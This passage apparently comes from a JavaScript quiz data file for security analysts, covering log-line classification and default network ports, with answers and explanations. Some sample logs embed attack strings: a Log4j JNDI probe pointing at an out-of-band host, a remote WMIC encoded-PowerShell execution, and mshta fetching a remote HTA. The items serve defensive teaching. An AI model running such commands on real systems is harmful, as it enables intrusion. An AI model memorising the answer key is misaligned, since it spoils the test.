      log: `action=managed_challenge rule="HTTP DDoS Attack Protection" requests_per_second=48200 target_uri="/api/v1/search"`,
      options: [
        "Layer 7 HTTP Flood DDoS Mitigated at Edge",
        "Normal Single-User Page Refresh",
        "Internal Database Backup Sync",
        "Valid Webhook Delivery"
      ],
      answer: "Layer 7 HTTP Flood DDoS Mitigated at Edge",
      why: "48,200 requests/second hitting a resource-intensive search endpoint is an application-layer DDoS flood."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\wbem\\WMIC.exe | CommandLine=wmic /node:10.10.4.22 process call create "powershell.exe -enc ..."`,
      options: [
        "Remote Process Execution via WMIC (Lateral Movement)",
        "Normal Windows System Restore Point Creation",
        "Local Disk Defragmentation Schedule",
        "Standard Outlook Spellcheck Launch"
      ],
      answer: "Remote Process Execution via WMIC (Lateral Movement)",
      why: "Using 'wmic /node:<IP> process call create' launches encoded PowerShell remotely on another workstation."
    },
    {
      source: "Linux /var/log/syslog",
      log: `Dec 20 06:25:01 web01 CRON[11022]: (root) CMD (test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily ))`,
      options: [
        "Normal Debian/Ubuntu Daily Maintenance Cron Execution",
        "Unauthorized Rootkit Persistence Script",
        "Active Reverse Shell Callback",
        "Kernel Panic Memory Dump"
      ],
      answer: "Normal Debian/Ubuntu Daily Maintenance Cron Execution",
      why: "Standard built-in '/etc/crontab' line that runs daily maintenance scripts at 6:25 AM."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=GetSecretValue | secretId=prod/stripe/live_api_key | userIdentity.arn=arn:aws:iam::123456789012:role/ecs-payment-task | sourceIPAddress=10.0.12.8`,
      options: [
        "Normal Microservice Fetching Its Own API Secret at Startup",
        "External Attacker Dumping All Secrets Manager Keys",
        "Public S3 Bucket Exposure",
        "CloudTrail Logging Tampering"
      ],
      answer: "Normal Microservice Fetching Its Own API Secret at Startup",
      why: "The production payment ECS task role retrieving its own Stripe secret from an internal private IP is expected behavior."
    },
    {
      source: "Web Access Log",
      log: `45.95.147.20 - - [20/Dec/2026:18:40:12 +0000] "GET / HTTP/1.1" 200 9412 "-" "\${jndi:dns://canary.interact.sh/a}"`,
      options: [
        "Log4j / JNDI Vulnerability Scanning Probe",
        "Normal Safari Browser Homepage Visit",
        "Valid RSS Feed Reader Request",
        "Routine CDN Cache Warmup"
      ],
      answer: "Log4j / JNDI Vulnerability Scanning Probe",
      why: "Injecting '${jndi:dns://...}' into the User-Agent header tests whether the server is vulnerable to Log4Shell."
    },
    {
      source: "Windows Security Event Log (ID 4732)",
      log: `EventID=4732 | SubjectUserName=CORP\\helpdesk01 | MemberName=CN=j.doe,CN=Users,DC=corp,DC=local | TargetUserName=Administrators`,
      options: [
        "User Added to Local Administrators Group",
        "Normal Printer Queue Pause",
        "User Changing Screen Resolution",
        "Routine Windows Time Sync"
      ],
      answer: "User Added to Local Administrators Group",
      why: "Event ID 4732 tracks additions to security-enabled local groups such as 'Administrators'."
    },
    {
      source: "Zeek SMTP Log",
      log: `mailfrom=ceo-urgent@micros0ft-support.com rcptto=payroll@company.com subject="Urgent Wire Transfer" attachment=invoice.iso`,
      options: [
        "Spoofed Domain BEC + Malicious ISO Attachment Delivery",
        "Normal Internal Payroll Approval",
        "Routine SaaS Billing Receipt",
        "Automated Calendar Invite"
      ],
      answer: "Spoofed Domain BEC + Malicious ISO Attachment Delivery",
      why: "Typosquatted sender domain paired with a disk image ('.iso') attachment is high-confidence malware/BEC."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734742001.12:3091): comm="iptables" a0="-F" uid=0`,
      options: [
        "Flushing All Host Firewall Rules (Impair Defenses)",
        "Normal SSH Key Login",
        "Routine Disk Usage Check",
        "Standard DNS Resolver Lookup"
      ],
      answer: "Flushing All Host Firewall Rules (Impair Defenses)",
      why: "Running 'iptables -F' wipes all active Linux firewall rules, exposing previously filtered ports."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=d.vance | LogonType=3 | AuthenticationPackageName=NTLM | KeyLength=0 | SourceNetworkAddress=10.10.8.14`,
      options: [
        "Potential Pass-the-Hash Lateral Movement (NTLM Network Logon with KeyLength 0)",
        "Normal Interactive SmartCard Login",
        "Routine Windows Update Reboot",
        "Local Screensaver Unlock"
      ],
      answer: "Potential Pass-the-Hash Lateral Movement (NTLM Network Logon with KeyLength 0)",
      why: "LogonType 3 using NTLM (instead of Kerberos) with KeyLength=0 from a peer workstation is a classic Pass-the-Hash indicator."
    },
    {
      source: "Kubernetes Audit Log",
      log: `verb=create resource=pods/exec namespace=production name=api-pod-7f9a user=admin@company.com command=["/bin/sh"]`,
      options: [
        "Interactive Shell Opened Inside Production Container",
        "Normal Container Health Probe",
        "Automated Image Pull from Registry",
        "Routine Horizontal Pod Scale-Down"
      ],
      answer: "Interactive Shell Opened Inside Production Container",
      why: "'pods/exec' launching '/bin/sh' inside a live production container warrants verification to ensure authorized debugging vs. compromise."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=10.10.1.25 DST=224.0.0.251 PROTO=UDP SPT=5353 DPT=5353 ACTION=ALLOW BYTES=118`,
      options: [
        "Normal Multicast DNS (mDNS / Bonjour) Local Service Discovery",
        "External C2 Data Exfiltration",
        "Inbound SQL Injection Attack",
        "BGP Route Hijack"
      ],
      answer: "Normal Multicast DNS (mDNS / Bonjour) Local Service Discovery",
      why: "UDP port 5353 to multicast group 224.0.0.251 is standard local mDNS discovery used by macOS/Windows/printers."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS | Principal: arn:aws:sts::123456789012:assumed-role/WebServerRole | RemoteIP: 91.132.44.10`,
      options: [
        "Stolen EC2 Instance Role Credentials Used Outside AWS Infrastructure",
        "Normal EC2 Instance Talking to S3 in Same Region",
        "Routine CloudWatch Log Delivery",
        "Scheduled RDS Snapshot Backup"
      ],
      answer: "Stolen EC2 Instance Role Credentials Used Outside AWS Infrastructure",
      why: "Temporary EC2 role credentials should only ever be used from inside AWS; seeing them used from an external IP proves SSRF/credential theft."
    },
    {
      source: "Web Access Log",
      log: `10.0.1.99 - - [20/Dec/2026:16:00:00 +0000] "GET /favicon.ico HTTP/1.1" 200 1150 "https://company.com" "Mozilla/5.0"`,
      options: [
        "Normal Browser Website Icon Request",
        "Web Shell Command Execution",
        "Cross-Site Scripting Payload",
        "Directory Brute-Force Attack"
      ],
      answer: "Normal Browser Website Icon Request",
      why: "Browsers automatically request '/favicon.ico' when loading any web page."
    },
    {
      source: "Sysmon Event ID 1 (ProcessCreate)",
      log: `Image=C:\\Windows\\System32\\mshta.exe | CommandLine=mshta.exe http://198.51.100`,
      options: [
        "LOLBin Execution of Remote Malicious HTML Application (HTA)",
        "Normal Microsoft Word Document Save",
        "Routine Windows Defender Update",
        "Standard PDF Printer Spooling"
      ],
      answer: "LOLBin Execution of Remote Malicious HTML Application (HTA)",
      why: "'mshta.exe' fetching and executing a remote '.hta' file over HTTP is a classic Living-off-the-Land malware execution vector."
    }
      ,{
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=krbtgt | LogonType=3 | SourceNetworkAddress=10.10.14.99 | WorkstationName=WS-FINANCE-04`,
      options: [
        "Golden Ticket / Forged Kerberos TGT Activity on Workstation",
        "Normal Domain Controller SYSVOL Replication",
        "Scheduled Windows Update Check",
        "Standard Local SmartCard Sign-In"
      ],
      answer: "Golden Ticket / Forged Kerberos TGT Activity on Workstation",
      why: "The built-in 'krbtgt' service account should never appear authenticating interactively or over the network from a finance workstation."
    }
  ],
   port: [
    {
      prompt: "TCP Port 22 is open on a Linux bastion host. Which service is listening?",
      options: ["SSH (Secure Shell)", "Telnet", "SMTP", "DNS"],
      answer: "SSH (Secure Shell)",
      why: "TCP 22 is the standard port for encrypted remote administration via SSH."
    },
    {
      prompt: "An external vulnerability scan finds TCP Port 23 open on a legacy network switch. Why is this a critical finding?",
      options: ["Telnet transmits usernames and passwords in cleartext", "HTTPS certificates are expired", "DNS zone transfers are enabled", "ICMP pings are blocked"],
      answer: "Telnet transmits usernames and passwords in cleartext",
      why: "Telnet (TCP 23) sends all keystrokes and credentials unencrypted over the wire; replace it with SSH (TCP 22)."
    },
    {
      prompt: "Which port and transport protocol does standard DNS name resolution primarily use for quick client queries?",
      options: ["UDP 53", "TCP 443", "UDP 161", "TCP 25"],
      answer: "UDP 53",
      why: "Standard DNS queries use UDP 53 for low-latency single-packet lookups (falling back to TCP 53 for large responses or zone transfers)."
    },
    {
      prompt: "A Windows workstation is exposed directly to the internet on TCP Port 3389. Which remote access protocol is exposed?",
      options: ["RDP (Remote Desktop Protocol)", "SMB File Sharing", "SNMP Management", "LDAP Directory"],
      answer: "RDP (Remote Desktop Protocol)",
      why: "TCP 3389 is Microsoft RDP—exposing it directly to the public internet is one of the top initial-access vectors for ransomware."
    },
    {
      prompt: "Your firewall blocks outbound TCP Port 25 from standard employee workstations. What does this prevent?",
      options: ["Compromised PCs sending direct SMTP spam/phishing emails", "Employees browsing HTTPS websites", "Automated Windows clock synchronization", "Internal Wi-Fi DHCP renewals"],
      answer: "Compromised PCs sending direct SMTP spam/phishing emails",
      why: "TCP 25 is unauthenticated SMTP mail relay; blocking it from user subnets stops spambots."
    },
    {
      prompt: "Which port is used for encrypted web traffic over TLS?",
      options: ["TCP 443", "TCP 80", "UDP 69", "TCP 110"],
      answer: "TCP 443",
      why: "HTTPS runs over TCP 443 using TLS encryption."
    },
    {
      prompt: "An attacker scans your internal subnet for TCP Port 445. What Windows service are they targeting?",
      options: ["SMB (Server Message Block) file shares", "DNS recursion", "NTP time servers", "Syslog collectors"],
      answer: "SMB (Server Message Block) file shares",
      why: "TCP 445 is SMB over TCP/IP, used for Windows file sharing and frequently targeted for lateral movement."
    },
    {
      prompt: "Which port pair does standard unencrypted FTP use for control commands and active data transfer?",
      options: ["TCP 21 (Control) and TCP 20 (Data)", "TCP 22 and TCP 23", "UDP 67 and UDP 68", "TCP 143 and TCP 993"],
      answer: "TCP 21 (Control) and TCP 20 (Data)",
      why: "Classic FTP uses TCP 21 for commands and TCP 20 for data—both in cleartext."
    },
    {
      prompt: "If you replace legacy FTP (TCP 21) with SFTP for secure file transfers, which single port needs to be allowed?",
      options: ["TCP 22", "TCP 990", "UDP 69", "TCP 445"],
      answer: "TCP 22",
      why: "SFTP (SSH File Transfer Protocol) runs entirely over SSH on TCP 22."
    },
    {
      prompt: "UDP Port 123 is permitted outbound from your domain controllers. Which essential infrastructure protocol uses UDP 123?",
      options: ["NTP (Network Time Protocol)", "SNMP", "TFTP", "RADIUS"],
      answer: "NTP (Network Time Protocol)",
      why: "NTP (UDP 123) keeps system clocks synchronized—critical for Kerberos authentication and accurate SIEM log timestamps."
    },
    {
      prompt: "A network engineer uses UDP Port 161 to poll CPU and interface metrics from routers. Which protocol is this?",
      options: ["SNMP (Simple Network Management Protocol)", "LDAP", "RDP", "Kerberos"],
      answer: "SNMP (Simple Network Management Protocol)",
      why: "SNMP agents listen on UDP 161 (and send asynchronous traps to UDP 162)."
    },
    {
      prompt: "Why should SNMPv1 and SNMPv2c on UDP 161 be replaced with SNMPv3?",
      options: ["SNMPv1/v2c send community strings in cleartext without encryption", "SNMPv1 only works over IPv6", "SNMPv2c requires TCP 443", "SNMPv1 disables routing tables"],
      answer: "SNMPv1/v2c send community strings in cleartext without encryption",
      why: "SNMPv3 adds authentication and AES encryption instead of cleartext 'public'/'private' community strings."
    },
    {
      prompt: "Which port is used for encrypted LDAP directory queries (LDAPS)?",
      options: ["TCP 636", "TCP 389", "TCP 88", "TCP 135"],
      answer: "TCP 636",
      why: "Standard LDAP uses TCP 389, while LDAPS (LDAP over TLS) uses TCP 636."
    },
    {
      prompt: "Active Directory clients communicate with Domain Controllers on TCP/UDP Port 88. Which authentication protocol uses port 88?",
      options: ["Kerberos", "RADIUS", "TACACS+", "NTLM"],
      answer: "Kerberos",
      why: "Port 88 is Kerberos ticket authentication in Active Directory environments."
    },
    {
      prompt: "Which two UDP ports handle automatic IP address assignment via DHCP?",
      options: ["UDP 67 (Server) and UDP 68 (Client)", "UDP 53 and UDP 123", "UDP 161 and UDP 162", "UDP 500 and UDP 4500"],
      answer: "UDP 67 (Server) and UDP 68 (Client)",
      why: "DHCP servers listen on UDP 67 and clients receive broadcasts on UDP 68."
    },
    {
      prompt: "A server is listening on TCP Port 1433. Which database engine is running?",
      options: ["Microsoft SQL Server (MSSQL)", "MySQL / MariaDB", "PostgreSQL", "MongoDB"],
      answer: "Microsoft SQL Server (MSSQL)",
      why: "TCP 1433 is the default database engine port for Microsoft SQL Server."
    },
    {
      prompt: "Which default TCP port does MySQL / MariaDB use?",
      options: ["TCP 3306", "TCP 5432", "TCP 1521", "TCP 6379"],
      answer: "TCP 3306",
      why: "MySQL and MariaDB listen on TCP 3306 by default."
    },
    {
      prompt: "You see internal application traffic connecting to TCP Port 5432. Which database is it?",
      options: ["PostgreSQL", "Oracle Database", "Microsoft SQL Server", "Redis"],
      answer: "PostgreSQL",
      why: "TCP 5432 is the standard port for PostgreSQL."
    },
    {
      prompt: "An attacker discovers an unauthenticated Redis cache exposed to the internet on TCP Port 6379. What is the immediate risk?",
      options: ["Unauthorized data theft and potential remote code execution via config writes", "Expired TLS browser warnings", "DNS amplification reflection", "DHCP lease starvation"],
      answer: "Unauthorized data theft and potential remote code execution via config writes",
      why: "Redis (TCP 6379) has no authentication enabled by default in older setups and should never be internet-exposed."
    },
    {
      prompt: "Which port is the default for MongoDB database instances?",
      options: ["TCP 27017", "TCP 9200", "TCP 3306", "TCP 8080"],
      answer: "TCP 27017",
      why: "MongoDB listens on TCP 27017 by default."
    },
    {
      prompt: "A security scan finds Elasticsearch listening without authentication on TCP Port 9200. Why is this urgent?",
      options: ["Anyone can query, dump, or wipe indexed logs and documents via HTTP REST API", "It blocks outbound email delivery", "It disables local SSH keys", "It causes ARP broadcast loops"],
      answer: "Anyone can query, dump, or wipe indexed logs and documents via HTTP REST API",
      why: "Elasticsearch exposes its HTTP JSON API on TCP 9200."
    },
    {
      prompt: "Which port does standard unencrypted Syslog forwarding use?",
      options: ["UDP 514", "TCP 443", "UDP 69", "TCP 22"],
      answer: "UDP 514",
      why: "Traditional Syslog sends log messages over UDP 514 (whereas TLS-encrypted Syslog typically uses TCP 6514)."
    },
    {
      prompt: "TFTP (Trivial File Transfer Protocol) uses UDP Port 69 to push boot images to VoIP phones and switches. Why is TFTP risky on untrusted networks?",
      options: ["It requires zero authentication and sends files unencrypted", "It uses heavy AES-256 overhead", "It blocks DNS resolution", "It only runs over HTTPS"],
      answer: "It requires zero authentication and sends files unencrypted",
      why: "TFTP (UDP 69) has no username/password prompt—anyone who can reach the port can read or write files."
    },
    {
      prompt: "Which port is used for encrypted email retrieval via IMAPS?",
      options: ["TCP 993", "TCP 143", "TCP 110", "TCP 25"],
      answer: "TCP 993",
      why: "Standard IMAP is TCP 143; encrypted IMAPS over TLS is TCP 993."
    },
    {
      prompt: "Which port is used for encrypted POP3S email retrieval?",
      options: ["TCP 995", "TCP 110", "TCP 587", "TCP 465"],
      answer: "TCP 995",
      why: "Unencrypted POP3 uses TCP 110, while encrypted POP3S uses TCP 995."
    },
    {
      prompt: "Modern email clients submit authenticated outbound mail using STARTTLS on which port?",
      options: ["TCP 587", "TCP 23", "UDP 53", "TCP 139"],
      answer: "TCP 587",
      why: "TCP 587 is the standard authenticated mail submission port."
    },
    {
      prompt: "An IPsec site-to-site VPN tunnel negotiates keys and traverses NAT firewalls using which two UDP ports?",
      options: ["UDP 500 (IKE) and UDP 4500 (NAT-T)", "UDP 67 and UDP 68", "UDP 161 and UDP 162", "UDP 137 and UDP 138"],
      answer: "UDP 500 (IKE) and UDP 4500 (NAT-T)",
      why: "ISAKMP/IKE key exchange uses UDP 500, and IPsec NAT-Traversal encapsulates traffic over UDP 4500."
    },
    {
      prompt: "Which protocol uses TCP Port 49 for centralized network device AAA (Authentication, Authorization, Accounting)?",
      options: ["TACACS+", "RADIUS", "Kerberos", "LDAP"],
      answer: "TACACS+",
      why: "Cisco's TACACS+ uses TCP 49 and encrypts the entire payload, unlike RADIUS (which uses UDP 1812/1813)."
    },
    {
      prompt: "Which UDP ports are standard for RADIUS authentication and accounting?",
      options: ["UDP 1812 and UDP 1813", "UDP 500 and UDP 4500", "UDP 67 and UDP 68", "UDP 514 and UDP 515"],
      answer: "UDP 1812 and UDP 1813",
      why: "Modern RADIUS uses UDP 1812 for authentication and UDP 1813 for accounting."
    },
    {
      prompt: "A Docker daemon API is accidentally exposed without TLS on TCP Port 2375. What can an external attacker immediately do?",
      options: ["Spin up a privileged container and take full root control of the host server", "Only view public Docker Hub images", "Reset the BIOS clock", "Block ICMP ping packets"],
      answer: "Spin up a privileged container and take full root control of the host server",
      why: "TCP 2375 is the unencrypted Docker REST API (2376 is TLS)—exposing it gives instant root access."
    },
    {
      prompt: "Which TCP port does the Kubernetes API server (`kube-apiserver`) listen on by default?",
      options: ["TCP 6443", "TCP 3389", "TCP 21", "TCP 1433"],
      answer: "TCP 6443",
      why: "Kubernetes clusters expose their HTTPS control-plane API on TCP 6443."
    },
    {
      prompt: "A penetration tester scans for TCP Port 5985 and 5986 on Windows servers. Which remote management protocol is this?",
      options: ["WinRM (Windows Remote Management / PowerShell Remoting)", "VNC Desktop Sharing", "Apple AirPlay", "NFS File Sharing"],
      answer: "WinRM (Windows Remote Management / PowerShell Remoting)",
      why: "WinRM listens on TCP 5985 (HTTP) and TCP 5986 (HTTPS) for remote PowerShell administration."
    },
    {
      prompt: "Which TCP port range is commonly associated with VNC (Virtual Network Computing) remote screen sharing?",
      options: ["TCP 5900+", "TCP 20–21", "TCP 80–81", "TCP 443–444"],
      answer: "TCP 5900+",
      why: "VNC displays start at TCP 5900 (display :0), 5901 (:1), etc."
    },
    {
      prompt: "Why do security teams block legacy NetBIOS ports (UDP 137–138, TCP 139) on modern networks?",
      options: ["They leak hostnames/shares and enable NBNS spoofing and credential relay attacks", "They encrypt traffic too slowly", "They conflict with HTTPS port 443", "They disable Wi-Fi roaming"],
      answer: "They leak hostnames/shares and enable NBNS spoofing and credential relay attacks",
      why: "NetBIOS over TCP/IP (ports 137–139) is a legacy broadcast protocol abused by tools like Responder."
    },
    {
      prompt: "Which port does Microsoft RPC Endpoint Mapper use to coordinate dynamic RPC services in Active Directory?",
      options: ["TCP 135", "TCP 22", "UDP 53", "TCP 8080"],
      answer: "TCP 135",
      why: "TCP 135 is the Windows RPC Endpoint Mapper used by DCOM, WMI, and AD replication."
    },
    {
      prompt: "A web developer runs a local staging proxy or Tomcat server on TCP Port 8080. Is TCP 8080 encrypted by default?",
      options: ["No—TCP 8080 is typically plain HTTP unless TLS is explicitly configured", "Yes—8080 is always TLS 1.3", "Yes—it automatically uses IPsec", "Only when accessed from Linux"],
      answer: "No—TCP 8080 is typically plain HTTP unless TLS is explicitly configured",
      why: "TCP 8080 and 8000 are alternate HTTP ports and carry cleartext traffic unless wrapped in TLS."
    },
    {
      prompt: "Which protocol uses TCP Port 179 to exchange routing tables between internet autonomous systems?",
      options: ["BGP (Border Gateway Protocol)", "OSPF", "RIP", "DHCP"],
      answer: "BGP (Border Gateway Protocol)",
      why: "BGP peers communicate over TCP 179 to advertise IP prefixes across the internet."
    },
    {
      prompt: "Which port does Network File System (NFSv4) use for Linux/Unix file sharing?",
      options: ["TCP 2049", "TCP 445", "TCP 3389", "UDP 161"],
      answer: "TCP 2049",
      why: "NFS runs on port 2049 (TCP/UDP)."
    },
    {
      prompt: "An attacker discovers TCP Port 111 (`rpcbind` / `portmapper`) open on a Linux server. What information does it leak?",
      options: ["A directory of all running RPC services and their dynamic ports (like NFS)", "The root user's plaintext password", "Active Wi-Fi WPA3 passphrases", "AWS IAM secret keys"],
      answer: "A directory of all running RPC services and their dynamic ports (like NFS)",
      why: "Portmapper (TCP/UDP 111) maps RPC program numbers to ports, aiding service enumeration."
    },
    {
      prompt: "Which port is standard for SIP (Session Initiation Protocol) VoIP call signaling without encryption?",
      options: ["UDP/TCP 5060", "TCP 443", "UDP 123", "TCP 22"],
      answer: "UDP/TCP 5060",
      why: "Unencrypted SIP uses port 5060, while TLS-encrypted SIPS uses TCP 5061."
    },
    {
      prompt: "A security analyst sees outbound traffic to TCP Port 6667–6669 from an infected workstation. Which legacy protocol often used by botnet C2 channels runs on 6667?",
      options: ["IRC (Internet Relay Chat)", "HTTPS", "SSH", "RDP"],
      answer: "IRC (Internet Relay Chat)",
      why: "TCP 6667 is standard IRC, historically used by botnets for command-and-control."
    },
    {
      prompt: "Which port does DNS over TLS (DoT) use to encrypt DNS queries?",
      options: ["TCP 853", "UDP 53", "TCP 80", "UDP 69"],
      answer: "TCP 853",
      why: "DNS over TLS (DoT) runs on dedicated port TCP 853 (whereas DNS over HTTPS uses TCP 443)."
    },
    {
      prompt: "Which port is the default for SOCKS5 proxy servers?",
      options: ["TCP 1080", "TCP 25", "UDP 53", "TCP 389"],
      answer: "TCP 1080",
      why: "SOCKS proxies default to TCP 1080—frequently seen when attackers set up pivot tunnels."
    },
    {
      prompt: "A Splunk Universal Forwarder sends logs to a Splunk Indexer on which default TCP port?",
      options: ["TCP 9997", "TCP 21", "UDP 123", "TCP 110"],
      answer: "TCP 9997",
      why: "Splunk receiving/indexing defaults to TCP 9997 (and Splunk Web defaults to TCP 8000)."
    },
    {
      prompt: "Which port is the default for Grafana monitoring dashboards?",
      options: ["TCP 3000", "TCP 22", "UDP 161", "TCP 636"],
      answer: "TCP 3000",
      why: "Grafana's web interface listens on TCP 3000 by default."
    },
    {
      prompt: "An exposed Jenkins CI/CD server on TCP Port 8080 without authentication allows anyone to open the Script Console. What is the impact?",
      options: ["Immediate Remote Code Execution (RCE) on the build server via Groovy scripts", "Only read-only CSS theme changes", "Automatic DNSSEC signing", "Harmless ping flood"],
      answer: "Immediate Remote Code Execution (RCE) on the build server via Groovy scripts",
      why: "Jenkins' Groovy Script Console executes arbitrary OS commands on the underlying server."
    },
    {
      prompt: "Which protocol uses UDP Port 5353 for zero-configuration local hostname discovery (Bonjour / Avahi)?",
      options: ["mDNS (Multicast DNS)", "BGP", "TACACS+", "SFTP"],
      answer: "mDNS (Multicast DNS)",
      why: "mDNS operates on UDP 5353 using multicast address 224.0.0.251."
    },
    {
      prompt: "Which port is used for Oracle Database TNS Listener connections by default?",
      options: ["TCP 1521", "TCP 3306", "TCP 5432", "TCP 27017"],
      answer: "TCP 1521",
      why: "Oracle Database listens on TCP 1521 by default."
    },
    {
      prompt: "A network firewall rule states: `ALLOW TCP ANY -> DMZ_WEB_VIP:443`. Is this a standard rule for a public web server?",
      options: ["Yes—public websites must accept inbound HTTPS (TCP 443) from any client IP", "No—port 443 must always be blocked from the internet", "No—websites run on UDP 53", "No—TCP 443 is only for printers"],
      answer: "Yes—public websites must accept inbound HTTPS (TCP 443) from any client IP",
      why: "Allowing inbound TCP 443 to a DMZ web server is standard practice for hosting public HTTPS sites."
    },
    {
      prompt: "Which port does PPTP (an outdated, cryptographically broken VPN protocol) use?",
      options: ["TCP 1723", "TCP 443", "UDP 51820", "TCP 22"],
      answer: "TCP 1723",
      why: "PPTP uses TCP 1723 and GRE—it suffers from severe MS-CHAPv2 vulnerabilities and should be replaced by WireGuard (UDP 51820) or IPsec."
    }
      ,{
      prompt: "Which UDP port does WireGuard modern VPN tunneling use by default?",
      options: ["UDP 51820", "TCP 1723", "TCP 23", "UDP 69"],
      answer: "UDP 51820",
      why: "WireGuard listens on UDP 51820 by default and stays silent unless packets carry a valid cryptographic handshake."
    },
    {
      prompt: "An internal IoT device is making outbound connections on TCP Port 1883. Which lightweight messaging protocol uses port 1883?",
      options: ["MQTT (unencrypted)", "HTTPS", "SSH", "Kerberos"],
      answer: "MQTT (unencrypted)",
      why: "IoT sensors commonly use MQTT on TCP 1883 (cleartext) or TCP 8883 (MQTT over TLS)."
    },
    {
      prompt: "Which port secures MQTT IoT messaging with TLS encryption?",
      options: ["TCP 8883", "TCP 1883", "TCP 80", "UDP 161"],
      answer: "TCP 8883",
      why: "TCP 8883 is the IANA-assigned port for MQTT over TLS."
    },
    {
      prompt: "A Linux server has TCP Port 514 open instead of UDP 514. Which reliable log transport typically uses TCP 514 or TCP 6514?",
      options: ["Syslog over TCP / TLS", "Anonymous FTP", "DHCP Relay", "NTP Sync"],
      answer: "Syslog over TCP / TLS",
      why: "Syslog over TCP (514) or TLS (6514) guarantees ordered log delivery without dropping packets like UDP."
    },
    {
      prompt: "Which port is the default for Apache Kafka message brokers?",
      options: ["TCP 9092", "TCP 443", "UDP 53", "TCP 22"],
      answer: "TCP 9092",
      why: "Apache Kafka brokers listen on TCP 9092 by default."
    },
    {
      prompt: "A penetration tester finds TCP Port 873 open on a backup server. Which file synchronization daemon uses port 873?",
      options: ["rsync", "Telnet", "SNMP", "RADIUS"],
      answer: "rsync",
      why: "The rsync daemon listens on TCP 873; if misconfigured without authentication, attackers can download entire backup trees."
    },
    {
      prompt: "Which TCP port is used for encrypted SMTP email submission using implicit TLS (SMTPS)?",
      options: ["TCP 465", "TCP 25", "TCP 110", "TCP 143"],
      answer: "TCP 465",
      why: "TCP 465 is implicit TLS email submission, while TCP 587 uses STARTTLS."
    },
    {
      prompt: "An attacker scans for TCP Port 1194 on your perimeter firewall. Which popular open-source VPN software defaults to port 1194?",
      options: ["OpenVPN", "WireGuard", "PPTP", "Cisco TACACS+"],
      answer: "OpenVPN",
      why: "OpenVPN defaults to UDP/TCP 1194."
    },
    {
      prompt: "Which port is the default for RabbitMQ AMQP message queues?",
      options: ["TCP 5672", "TCP 3389", "UDP 123", "TCP 21"],
      answer: "TCP 5672",
      why: "RabbitMQ uses TCP 5672 for AMQP traffic (and TCP 15672 for its web management console)."
    },
    {
      prompt: "A cloud security audit flags TCP Port 27017 open to `0.0.0.0/0` on a production VM. What is exposed?",
      options: ["MongoDB database instance", "SSH bastion", "Nginx HTTPS proxy", "DNS authoritative server"],
      answer: "MongoDB database instance",
      why: "Exposing TCP 27017 publicly invites automated bots that wipe MongoDB collections and leave ransom notes."
    },
    {
      prompt: "Which port does Prometheus time-series monitoring server use for its web UI and API by default?",
      options: ["TCP 9090", "TCP 3000", "TCP 22", "UDP 53"],
      answer: "TCP 9090",
      why: "Prometheus runs on TCP 9090 by default."
    },
    {
      prompt: "A network printer is listening on TCP Port 9100 (RAW / JetDirect). Why should TCP 9100 be segmented on a printer VLAN?",
      options: ["Anyone who can reach TCP 9100 can send raw PostScript/PJL commands or dump print jobs", "It uses too much DNS bandwidth", "It disables DHCP on switches", "It forces all laptops onto 2.4 GHz Wi-Fi"],
      answer: "Anyone who can reach TCP 9100 can send raw PostScript/PJL commands or dump print jobs",
      why: "RAW printing on TCP 9100 lacks authentication and can be abused to read printer memory or pivot on flat networks."
    },
    {
      prompt: "Which port does Windows Global Catalog LDAP queries use in multi-domain Active Directory environments?",
      options: ["TCP 3268 (and TCP 3269 for TLS)", "TCP 80", "UDP 69", "TCP 25"],
      answer: "TCP 3268 (and TCP 3269 for TLS)",
      why: "Active Directory Global Catalog searches run over TCP 3268 (cleartext) and TCP 3269 (LDAPS)."
    },
    {
      prompt: "An external scan shows TCP Port 110 open on an old mail server. Which unencrypted mail protocol is running?",
      options: ["POP3", "IMAPS", "SSH", "SFTP"],
      answer: "POP3",
      why: "TCP 110 is cleartext POP3; replace it with POP3S on TCP 995."
    },
    {
      prompt: "Which port is the default for Memcached distributed memory caching?",
      options: ["TCP/UDP 11211", "TCP 443", "TCP 22", "UDP 123"],
      answer: "TCP/UDP 11211",
      why: "Exposed UDP 11211 Memcached servers have been heavily abused for massive DDoS amplification attacks."
    },
    {
      prompt: "Why is exposing UDP Port 11211 (Memcached) or UDP Port 1900 (SSDP) to the internet dangerous even if no sensitive data is stored?",
      options: ["Attackers spoof victim IPs to bounce massive DDoS amplification traffic off them", "It corrupts local NTFS hard drives", "It resets Active Directory KRBTGT passwords", "It disables browser TLS 1.3"],
      answer: "Attackers spoof victim IPs to bounce massive DDoS amplification traffic off them",
      why: "Connectionless UDP protocols that return large responses to small requests are prime DDoS reflection amplifiers."
    },
    {
      prompt: "Which port does HTTP/3 (QUIC) use for encrypted web transport?",
      options: ["UDP 443", "TCP 21", "UDP 69", "TCP 23"],
      answer: "UDP 443",
      why: "HTTP/3 runs over QUIC on UDP 443 for faster multiplexed connections."
    },
    {
      prompt: "A security analyst notices outbound TCP Port 9001 and 9030 connections from a corporate workstation. Which anonymity network commonly uses those ports?",
      options: ["Tor (The Onion Router)", "Microsoft Teams", "Windows Update", "Apple iCloud"],
      answer: "Tor (The Onion Router)",
      why: "Tor relays and directory authorities frequently operate on TCP 9001 and 9030."
    },
    {
      prompt: "Which TCP port is used by default for HashiCorp Vault secret management APIs?",
      options: ["TCP 8200", "TCP 22", "UDP 53", "TCP 1433"],
      answer: "TCP 8200",
      why: "HashiCorp Vault listens on TCP 8200 by default."
    },
    {
      prompt: "An engineer connects to a Cassandra NoSQL database cluster. Which default CQL client port is used?",
      options: ["TCP 9042", "TCP 3306", "TCP 5432", "TCP 1521"],
      answer: "TCP 9042",
      why: "Apache Cassandra native CQL clients connect on TCP 9042."
    },
    {
      prompt: "Which port is the default for etcd, the distributed key-value store backing Kubernetes clusters?",
      options: ["TCP 2379", "TCP 80", "UDP 161", "TCP 25"],
      answer: "TCP 2379",
      why: "etcd listens on TCP 2379 for client requests; exposing it without client cert auth compromises the entire Kubernetes cluster."
    },
    {
      prompt: "A Windows firewall rule allows TCP Port 139. Which legacy Windows networking service uses TCP 139?",
